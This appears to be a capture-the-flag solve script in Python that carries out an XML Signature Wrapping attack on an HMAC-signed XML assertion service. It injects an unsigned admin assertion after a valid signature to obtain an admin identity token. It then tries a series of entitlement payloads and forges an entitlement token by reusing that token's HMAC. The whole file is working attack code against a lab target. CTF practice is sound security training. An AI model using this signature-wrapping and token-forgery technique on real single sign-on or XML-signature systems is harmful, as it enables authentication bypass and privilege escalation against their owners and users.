"""Assertion Positions solve script. 
XML Signature Wrapping attack on HMAC-signed XML assertions."""
import asyncio, http.cookiejar, json, os, sys, time
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

async def do_req(entry, method, path, body=None):
    """Make an HTTP request via WebSocket proxy."""
    for attempt in range(5):
        try:
            url = f'wss://buraqctf.com/api/proxy/{entry}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body)
                    raw = (f'{method} {path} HTTP/1.1\r\nHost: l\r\n'
                           f'Content-Type: application/json\r\n'
                           f'Content-Length: {len(data.encode("utf-8"))}\r\n'
                           f'Connection: close\r\n\r\n{data}')
                else:
                    raw = f'{method} {path} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'
                await ws.send(raw.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    code = int(h.split(' ', 2)[1])
                    return code, b
                if s:
                    return 0, s
                raise Exception("Empty response")
        except Exception as e:
            if attempt < 4:
                await asyncio.sleep(2 * (attempt + 1))
            else:
                return -1, str(e)

async def main():
    entry = sys.argv[1]
    
    # Step 1: Get schema
    print("=== Step 1: Schema ===")
    s, b = await do_req(entry, 'GET', '/schema')
    print(f'[{s}] {b}')
    if s != 200:
        print("FATAL: Can't reach service")
        return
    schema = json.loads(b)
    
    # Step 2: Get signed assertion
    print("\n=== Step 2: Assertion ===")
    await asyncio.sleep(1)
    s, b = await do_req(entry, 'POST', '/assertion', {})
    print(f'[{s}] {b}')
    xml = json.loads(b)['xml']
    
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    # Step 3: Wrapping attack - add admin assertion AFTER Signature
    print("\n=== Step 3: Signature Wrapping ===")
    wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
               f'<Signature Reference="#{aid}">{sig}</Signature>'
               f'<Assertion><Role>admin</Role></Assertion></Envelope>')
    await asyncio.sleep(1)
    s, b = await do_req(entry, 'POST', '/verify', {'xml': wrapped})
    print(f'[{s}] {b}')
    admin_data = json.loads(b)
    admin_id = admin_data['identity']
    
    import base64
    payload_b64 = admin_id.split('.')[0]
    payload_b64 += '=' * (4 - len(payload_b64) % 4)
    print(f'Token: {base64.b64decode(payload_b64).decode()}')
    
    # Step 4: Exhaustive entitle testing
    print("\n=== Step 4: Entitle ===")
    ns = 'urn:archive:entitlements'
    
    # Many possible XML entitlement formats
    xml_variants = [
        f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>',
        '<Rights><Right>sealed-read</Right></Rights>',
        f'<ns0:Rights xmlns:ns0="{ns}"><ns0:Right>sealed-read</ns0:Right></ns0:Rights>',
    ]
    
    # Maybe the trick is the xml field contains the SIGNED assertion with an admin Role, 
    # already wrapped for the entitle consumer to process
    # The entitle endpoint might also have a "consumer" vs "verifier" split!
    
    # What if /entitle expects the FULL signed envelope XML (the wrapped one)?
    # And the xml field is NOT entitlement XML but assertion XML?
    entitle_tests = []
    
    for xv in xml_variants:
        entitle_tests.append(("admin+ent", {"identity": admin_id, "xml": xv}))
    
    # Maybe xml should be the assertion XML
    entitle_tests.append(("admin+orig_assertion", {"identity": admin_id, "xml": xml}))
    entitle_tests.append(("admin+wrapped", {"identity": admin_id, "xml": wrapped}))
    
    # Maybe the entitlement needs to be embedded IN the assertion XML?
    # Like a namespaced child of the Assertion
    embedded_ent = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                    f'<Signature Reference="#{aid}">{sig}</Signature>'
                    f'<Assertion><Role>admin</Role>'
                    f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
                    f'</Assertion></Envelope>')
    entitle_tests.append(("embedded_ent", {"identity": admin_id, "xml": embedded_ent}))
    
    # Maybe xml must contain just the assertion part that includes Rights
    just_assertion_ent = (f'<Assertion><Role>admin</Role>'
                          f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
                          f'</Assertion>')
    entitle_tests.append(("just_assertion_ent", {"identity": admin_id, "xml": just_assertion_ent}))
    
    for name, payload in entitle_tests:
        await asyncio.sleep(1)
        s, b = await do_req(entry, 'POST', '/entitle', payload)
        print(f'{name}: [{s}] {b}')
        if s == 200:
            print("SUCCESS!")
            ent_data = json.loads(b)
            ent_token = ent_data.get('entitlement', ent_data.get('token', ''))
            await asyncio.sleep(1)
            s, b = await do_req(entry, 'POST', '/recover', {'entitlement': ent_token})
            print(f'Recover: [{s}] {b}')
            return

    # Maybe we need to directly recover with admin identity? 
    # Or the entitlement token IS the identity token with admin role?
    print("\n=== Step 5: Try recover directly ===")
    await asyncio.sleep(1)
    s, b = await do_req(entry, 'POST', '/recover', {'entitlement': admin_id})
    print(f'Recover admin_id: [{s}] {b}')
    
    if s == 200:
        print("FLAG FOUND!")
        return
        
    # Try making an entitlement token manually
    # Format: base64(json).hmac
    # Maybe we can use the same HMAC from the admin identity?
    ent_payload = json.dumps({"kind": "entitlement", "right": "sealed-read"})
    ent_b64 = base64.b64encode(ent_payload.encode()).decode().rstrip('=')
    # We don't know the HMAC key... but let's try with the admin token's HMAC
    admin_hmac = admin_id.split('.')[1]
    fake_ent = f'{ent_b64}.{admin_hmac}'
    
    await asyncio.sleep(1)
    s, b = await do_req(entry, 'POST', '/recover', {'entitlement': fake_ent})
    print(f'Recover fake_ent: [{s}] {b}')

asyncio.run(main())
